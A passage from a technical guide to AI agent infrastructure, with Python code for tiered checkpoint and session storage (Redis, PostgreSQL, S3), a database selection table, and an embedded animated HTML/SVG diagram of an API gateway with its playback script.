    agent_id: str
    conversation_id: str
    step_number: int
    messages: tuple  # Immutable tuple instead of list
    pending_tool_calls: tuple
    metadata: dict
    timestamp: str
    checksum: str


class CheckpointStore:
    """Distributed checkpoint storage for agent state."""

    def __init__(self, redis_client, s3_client, bucket: str):
        self.redis = redis_client
        self.s3 = s3_client
        self.bucket = bucket

    async def save(
        self,
        agent_id: str,
        conversation_id: str,
        step: int,
        messages: list,
        pending_tools: list,
        metadata: dict,
    ) -> AgentCheckpoint:
        """Save agent state as a checkpoint."""
        # Create immutable checkpoint
        data = {
            "agent_id": agent_id,
            "conversation_id": conversation_id,
            "step_number": step,
            "messages": messages,
            "pending_tool_calls": pending_tools,
            "metadata": metadata,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }

        checksum = hashlib.sha256(
            json.dumps(data, sort_keys=True).encode()
        ).hexdigest()[:16]

        checkpoint = AgentCheckpoint(
            **data,
            messages=tuple(messages),
            pending_tool_calls=tuple(pending_tools),
            checksum=checksum,
        )

        key = f"checkpoint:{agent_id}:{conversation_id}:{step}"

        # Hot storage in Redis (fast access, 24h TTL)
        await self.redis.setex(
            key,
            86400,
            json.dumps({**data, "checksum": checksum}),
        )

        # Cold storage in S3 (permanent, cheap)
        s3_key = f"checkpoints/{agent_id}/{conversation_id}/{step}.json"
        self.s3.put_object(
            Bucket=self.bucket,
            Key=s3_key,
            Body=json.dumps({**data, "checksum": checksum}),
        )

        return checkpoint

    async def load_latest(
        self, agent_id: str, conversation_id: str
    ) -> AgentCheckpoint | None:
        """Load the most recent checkpoint for an agent conversation."""
        # Try Redis first (hot path)
        pattern = f"checkpoint:{agent_id}:{conversation_id}:*"
        keys = await self.redis.keys(pattern)

        if keys:
            latest_key = sorted(keys)[-1]
            data = json.loads(await self.redis.get(latest_key))
            return AgentCheckpoint(
                **{
                    **data,
                    "messages": tuple(data["messages"]),
                    "pending_tool_calls": tuple(data["pending_tool_calls"]),
                }
            )

        # Fall back to S3 (cold path)
        return await self._load_from_s3(agent_id, conversation_id)

    async def _load_from_s3(
        self, agent_id: str, conversation_id: str
    ) -> AgentCheckpoint | None:
        prefix = f"checkpoints/{agent_id}/{conversation_id}/"
        response = self.s3.list_objects_v2(
            Bucket=self.bucket, Prefix=prefix
        )
        objects = response.get("Contents", [])
        if not objects:
            return None

        latest = sorted(objects, key=lambda x: x["Key"])[-1]
        obj = self.s3.get_object(Bucket=self.bucket, Key=latest["Key"])
        data = json.loads(obj["Body"].read())

        return AgentCheckpoint(
            **{
                **data,
                "messages": tuple(data["messages"]),
                "pending_tool_calls": tuple(data["pending_tool_calls"]),
            }
        )
```

### Database Choices for Agent State

```
DATABASE SELECTION GUIDE:

+------------------+-------------------+------------------------+
| Database         | Best For          | Agent Use Case         |
+------------------+-------------------+------------------------+
| Redis            | Hot state,        | Active conversation    |
|                  | sub-ms latency    | state, rate limiting,  |
|                  |                   | session data           |
+------------------+-------------------+------------------------+
| PostgreSQL       | Structured data,  | User accounts, agent   |
|                  | transactions,     | configs, audit logs,   |
|                  | complex queries   | conversation history   |
+------------------+-------------------+------------------------+
| DynamoDB/Cosmos  | Key-value at      | Conversation storage,  |
|                  | massive scale,    | checkpoints, session   |
|                  | auto-scaling      | state (serverless)     |
+------------------+-------------------+------------------------+
| S3/GCS           | Large blobs,      | Artifacts, full        |
|                  | cheap storage     | transcripts, backups   |
+------------------+-------------------+------------------------+
| Pinecone/        | Vector similarity | Long-term memory,      |
| Weaviate/pgvector| search            | semantic search over   |
|                  |                   | past conversations     |
+------------------+-------------------+------------------------+
| SQLite           | Embedded, local   | Local agent state,     |
|                  | single-process    | dev/testing, CLI tools |
+------------------+-------------------+------------------------+

TYPICAL PRODUCTION STACK:
  Redis (hot) + PostgreSQL (warm) + S3 (cold) + pgvector (memory)
```

### Session Persistence Pattern

```python
from contextlib import asynccontextmanager


class SessionManager:
    """
    Manages agent sessions with tiered storage.

    Hot:  Redis (active sessions, <1ms access)
    Warm: PostgreSQL (recent sessions, <10ms access)
    Cold: S3 (archived sessions, <100ms access)
    """

    def __init__(self, redis_client, db_pool, s3_client):
        self.redis = redis_client
        self.db = db_pool
        self.s3 = s3_client

    @asynccontextmanager
    async def session(self, session_id: str):
        """Load session, yield for use, then persist changes."""
        state = await self._load(session_id)
        try:
            yield state
        finally:
            await self._save(session_id, state)

    async def _load(self, session_id: str) -> dict:
        # Try hot storage first
        cached = await self.redis.get(f"session:{session_id}")
        if cached:
            return json.loads(cached)

        # Try warm storage
        async with self.db.acquire() as conn:
            row = await conn.fetchrow(
                "SELECT state FROM agent_sessions WHERE id = $1",
                session_id,
            )
            if row:
                state = json.loads(row["state"])
                # Promote back to hot storage
                await self.redis.setex(
                    f"session:{session_id}", 3600, row["state"]
                )
                return state

        # Try cold storage
        return await self._load_from_s3(session_id)

    async def _save(self, session_id: str, state: dict):
        serialized = json.dumps(state)

        # Always write to hot + warm
        await self.redis.setex(f"session:{session_id}", 3600, serialized)

        async with self.db.acquire() as conn:
            await conn.execute(
                """
                INSERT INTO agent_sessions (id, state, updated_at)
                VALUES ($1, $2, NOW())
                ON CONFLICT (id) DO UPDATE
                SET state = $2, updated_at = NOW()
                """,
                session_id,
                serialized,
            )
```

---

## 6. API Gateway for Agents

### Gateway Architecture

```html preview title="Gateway Architecture"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Gateway Architecture</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 2800ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1000px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 960px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="5" data-step-current="5" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Gateway Architecture</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 960 960" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-8-8-title 10-agent-infrastructure-8-8-desc">
        <title id="10-agent-infrastructure-8-8-title">Gateway Architecture</title>
        <desc id="10-agent-infrastructure-8-8-desc">Architecture diagram for Gateway Architecture illustrating relationships across Clients (Web, Mobile, CLI, API), Auth: JWT / API Key, Rate Limit: Per user, per model, Router: /chat -&gt; WS, /agent -&gt; Queue, /batch -&gt; Batch</desc>
        <defs>
          <pattern id="10-agent-infrastructure-8-8-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-8-8-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-8-8-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-8-8-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-8-8-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-8-8-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 620,140 V 172 Q 620,180 612,180 H 488 Q 480,180 480,188 V 248" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-8-8-arrow)"/>
        <path class="dd-line-muted" d="M 484,316 V 348 Q 484,352 480,352 H 480 Q 476,352 476,356 V 420" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-8-8-arrow)"/>
        <path class="dd-line-accent" d="M 488,504 V 532 Q 488,540 480,540 H 480 Q 472,540 472,548 V 608" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-8-8-arrow-accent)"/>
        <path class="dd-line-muted" d="M 457,676 V 704 Q 457,712 449,712 H 284 Q 276,712 276,720 V 812" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-8-8-arrow)"/>
        <path class="dd-line-muted" d="M 492,676 V 728 H 496 V 812" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-8-8-arrow)"/>
        <path class="dd-line-muted" d="M 527,676 V 736 Q 527,744 535,744 H 680 Q 688,744 688,752 V 812" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-8-8-arrow)"/>
        <path data-motion-item data-step="4" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 488,504 V 532 Q 488,540 480,540 H 480 Q 472,540 472,548 V 608"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: Clients (Web, Mobile, CLI, API), Auth: JWT / API Key">
          <rect class="dd-mask" x="256" y="76" width="224" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="256" y="76" width="224" height="68" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="264" y="82" width="32" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="280" y="91" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
          <text class="dd-txt-ink" x="368" y="114" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Clients (Web, Mobile, CLI,</text>
          <text class="dd-txt-ink" x="368" y="129" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">API)</text>
          <rect class="dd-mask" x="532" y="76" width="176" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-security" x="532" y="76" width="176" height="64" rx="6" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
          <rect class="dd-tag-focal" x="540" y="82" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="556" y="91" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AUTH</text>
          <text class="dd-txt-ink" x="620" y="119" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Auth: JWT / API Key</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Rate Limit">
          <rect class="dd-mask" x="404" y="248" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="404" y="248" width="152" height="68" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="412" y="254" width="28" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="426" y="263" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="480" y="285" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Rate Limit</text>
          <text class="dd-txt-muted" x="480" y="303" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Per user, per model</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Router">
          <rect class="dd-mask" x="380" y="420" width="200" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="380" y="420" width="200" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="388" y="426" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="402" y="435" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="480" y="459" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Router</text>
          <text class="dd-txt-muted" x="480" y="477" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">/chat -&gt; WS, /agent -&gt; Queue,</text>
          <text class="dd-txt-muted" x="480" y="490" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">/batch -&gt; Batch</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Logging">
          <rect class="dd-mask" x="404" y="608" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="404" y="608" width="152" height="68" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="412" y="614" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="428" y="623" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CORE</text>
          <text class="dd-txt-ink" x="480" y="645" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Logging</text>
          <text class="dd-txt-muted" x="480" y="663" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Structured traces</text>
          <text class="dd-wm-accent" x="548" y="670" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: WebSocket Handler, Queue Worker, Batch Processor">
          <rect class="dd-mask" x="196" y="812" width="160" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="196" y="812" width="160" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="204" y="818" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="218" y="827" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="276" y="855" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">WebSocket Handler</text>
          <rect class="dd-mask" x="408" y="812" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="408" y="812" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="416" y="818" width="36" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="434" y="827" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="484" y="855" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Queue Worker</text>
          <rect class="dd-mask" x="612" y="812" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="612" y="812" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="620" y="818" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="634" y="827" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="688" y="855" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Batch Processor</text>
        </g>
        <line class="dd-rule" x1="40" y1="908" x2="920" y2="908" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="924" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="936" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="944" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-security" x="150" y="936" width="14" height="10" rx="2" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
        <text class="dd-txt-muted" x="170" y="944" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Security / policy</text>
        <rect class="dd-box-backend" x="280" y="936" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="300" y="944" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-focal" x="395" y="936" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="415" y="944" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>5</span> of 5</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
